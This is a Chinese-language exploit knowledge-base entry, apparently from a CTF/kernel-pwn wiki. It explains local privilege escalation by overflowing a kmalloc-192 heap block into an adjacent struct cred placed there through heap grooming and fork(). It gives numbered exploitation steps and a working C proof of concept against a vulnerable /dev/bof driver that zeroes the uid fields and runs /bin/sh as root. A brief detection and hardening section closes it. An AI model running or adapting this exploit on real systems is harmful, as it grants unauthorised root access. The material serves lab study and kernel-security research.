---
id: binary-pwn-kernel-heap-overflow-adjacent-cred-struct-kmalloc-192-fork-lpe
title: 内核堆溢出打相邻 cred：cred 0xa8 字节实占 kmalloc-192（0xc0），先 80 次 0xa8 分配清碎片让后续 10 块连续（间距 0xc0），free 中间块后 fork 让子进程 cred 落位，再从上一块溢出 0xc0+0x30 字节把 uid..egid 清零
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-heap-overflow-adjacent-cred-struct-kmalloc-192-fork-zero-uid
tags:
- kernel
- pwn
- heap-overflow
- cred
- fork
- kmalloc-192
- slub
- privilege-escalation
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1461
  verified_at: '2026-12-21T07:14:15+08:00'
  notes: 已对照原文核对；cred 0xa8 实占 0xc0、80 次清碎片后 10 块间距 0xc0（截图一致）、free idx5 后 fork、从 ptr[4] 溢出 0xc0+0x30 清零 cred id 字段，PoC 已按原文改为 fork 后先溢出再分支。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-heap-overflow-adjacent-cred-struct-kmalloc-192-fork-lpe/
draft: false
kb_aliases:
- 堆溢出改 cred
- kmalloc-192 cred
- 相邻 cred 结构体溢出
- fork cred 复用
- cred 0xa8 0xc0
- 清理堆碎片 0xa8 80 次
---

## 一句话结论

`struct cred` 为 0xa8 字节，SLUB 向上取整实际占 kmalloc-192 的 0xc0 块。利用驱动「kfree 不清空指针 + copy_from_user 长度不限」的堆写接口：先用 80 次 0xa8 分配清掉内存碎片，让随后 10 个 0xa8 块地址连续（间距 0xc0）；free 中间一块后 `fork()`，子进程新分配的 cred 正好落进那个空槽；从相邻的前一块溢出 `0xc0 + 0x30` 字节（前 0xc0 覆盖自身，后 0x30 覆盖 cred 开头），把 uid/gid/suid/sgid/euid/egid... 清零，子进程 `getuid()==0` 后 `system("/bin/sh")` 得 root。

## 原理

- **cred 的尺寸与缓存**：`struct cred` 0xa8 字节（编译同版本内核 gdb 查看），slub 按 slab 向上对齐 → 实际分配 0xc0（kmalloc-192/cred_jar 合并进同尺寸缓存）。原文用 10 次 0xa8 分配验证：打印的地址间距 0xc0（…a300、…a3c0、…a480、…a540、…a600…）。
- **清碎片的意义**：slub 的 freelist 顺序与部分页碎片会让新分配不连续；先做 80 次 0xa8 分配把零散空闲块占掉（原文称 clear heap），后续 10 次分配才连续相邻，为「相邻溢出」做堆风水。
- **fork 让 cred 落位**：`fork()` 为新进程用 `prepare_creds()` 复制一份 cred（同尺寸缓存分配）。先 `kfree(ptr[5])`（驱动不置空，仅作释放用）腾出槽位，再 fork，子进程的 cred 就会分配到该槽；此时 ptr[4] 与 ptr[5] 两块相邻（ptr[5] 即 cred 起址）。
- **溢出覆盖**：驱动没有限制 copy_from_user 的 len——对 ptr[4] 写 `0xc0 + 0x30` 字节：前 0xc0 是 ptr[4] 自己的块，后 0x30 字节越过块尾覆盖相邻的 cred。全零数据把 cred 的 uid、gid、suid、sgid、euid、egid 等字段写成 0（可能含 usage 归零，但短窗口内可用）。
- **提权**：子进程里 `getuid()` 返回 0，即可 `system("/bin/sh")`（此时该进程所有 *id 中 euid/egid 等已为 0）。父进程 `wait(0)`。
- **为什么走数据攻击**：不需要 ROP/SMEP 绕过、不需要泄露 KASLR，只靠「相邻堆溢出 + cred 数据清零」。
- **前提**：cred 必须与驱动的 kmalloc(0xa8) 落在同一缓存（老内核 cred_jar 与 kmalloc-192 同尺寸可合并，或 CONFIG 使然；若 cred_jar 独立不合并，需改用其它 victim/堆风水）；堆布局可稳定（无 freelist 随机化/加固）。

## 触发条件

- 存在可向 kmalloc-0xa8/0xc0 尺寸对象做**越界写**（长度不限的 copy_from_user）且能控制分配/释放时机的接口；kfree 后不清空指针便于回收槽位。
- 普通用户可 `fork()`；目标内核的 cred 从同尺寸 slab 分配（常见老版本）。
- 无 `CONFIG_SLAB_FREELIST_RANDOM`/`HARDENED` 或可绕；未开 `CONFIG_DEBUG_CREDENTIALS`。
- 无需 KASLR/SMEP 绕过（纯数据攻击）。

## 利用步骤

1. 确认 cred 大小 0xa8、slab 实际 0xc0（编译内核 gdb 或看分配地址间距）。
2. 打开 10 个设备 fd（fds[0..9]）。
3. 循环 80 次 `ioctl(fds[0], 5, {len=0xa8, idx=1})` 清堆碎片。
4. 对 i=0..9 `ioctl(fds[i], 5, {len=0xa8, idx=i})`，得到 10 个连续 0xc0 块。
5. `ioctl(fds[5], 7, {idx=5})` 释放 idx 5（ptr[5] 悬空但不影响）。
6. `fork()`：子进程的 cred 分配到 ptr[5] 的地址（与 ptr[4] 相邻）。
7. 对 ptr[4] 做 `ioctl(fds[4], 8, {idx=4, len=0xc0+0x30, buf=全零})` → 溢出覆盖 cred 开头 0x30 字节。
8. 子进程 `getuid()==0` → `system("/bin/sh")`；父进程 wait。

## PoC

```c
struct param { size_t len; char *buf; unsigned long idx; };
int fds[10];
for (int i = 0; i < 10; ++i) fds[i] = open("/dev/bof", O_RDWR);

struct param p = { .len = 0xa8, .buf = malloc(0xa8) };
for (int i = 0; i < 80; ++i) { p.idx = 1; ioctl(fds[0], 5, &p); }   // clear heap
for (int i = 0; i < 10; ++i) { p.idx = i; ioctl(fds[i], 5, &p); }   // 10 x 0xa8，连续 0xc0
p.idx = 5; ioctl(fds[5], 7, &p);                                    // free -> cred 槽位空出
int pid = fork();                                                   // 子进程 cred 落在 ptr[5]
p.idx = 4; p.len = 0xc0 + 0x30;
memset(p.buf, 0, p.len);
ioctl(fds[4], 8, &p);           // fork 后父子进程都先执行：从 ptr[4] 溢出覆写相邻 cred
if (pid == 0) {
    if (getuid() == 0) system("/bin/sh");
} else {
    wait(0);
}
```

## 变体与关联

- 同驱动的控制流路线（tty_struct ops 劫持 + xchg eax,esp 栈迁移）：[[binary-pwn-kernel-ptr-array-uaf-heap-overflow-tty-struct-ops-xchg-eax-esp-pivot-rop]]；同驱动的 UAF+addr_limit 路线：[[binary-pwn-kernel-thread-info-addr-limit-stack-mask-pipe-arb-rw-cred-lpe]]。
- 同为「cred 落在 0xa8/0xc0 槽位并清零」的 UAF 路线：[[binary-pwn-kernel-babydriver-cred-struct-uaf-hijack]]（babydriver 全局 buffer UAF + fork）。
- 其它 kmalloc-192 相邻 cred 的实战 CVE：[[binary-pwn-kernel-cve-2017-7184-xfrm-replay-window-oob-zero-cred-lpe]]；页级跨缓存溢出：[[binary-pwn-kernel-cross-cache-overflow-adjacent-page-cred]]。
- 变体：不清 0 整段而是只写 uid/euid 字段；不看 cred 而是打 cred 的 cap_*；用 msg_msg/tty_struct 等做堆喷。
- 也可对 cred 的 uid 字段单点写 0（不覆盖 usage 可减少引用计数问题）。

## 检测与防御

- 驱动侧：copy_from_user 前校验 len <= 该槽已分配大小；kfree 后置空；idx 越界检查。
- 内核加固：`CONFIG_SLAB_FREELIST_HARDENED`/`RANDOM`、`CONFIG_DEBUG_CREDENTIALS`、`CONFIG_HARDENED_USERCOPY`、KASAN；cred 独立 kmem_cache 不与 kmalloc 合并。
- 检测：同一设备反复 0xa8 分配（80 次）与 fork 组合、getuid 突变；内核 KASAN 报告 slab-out-of-bounds。
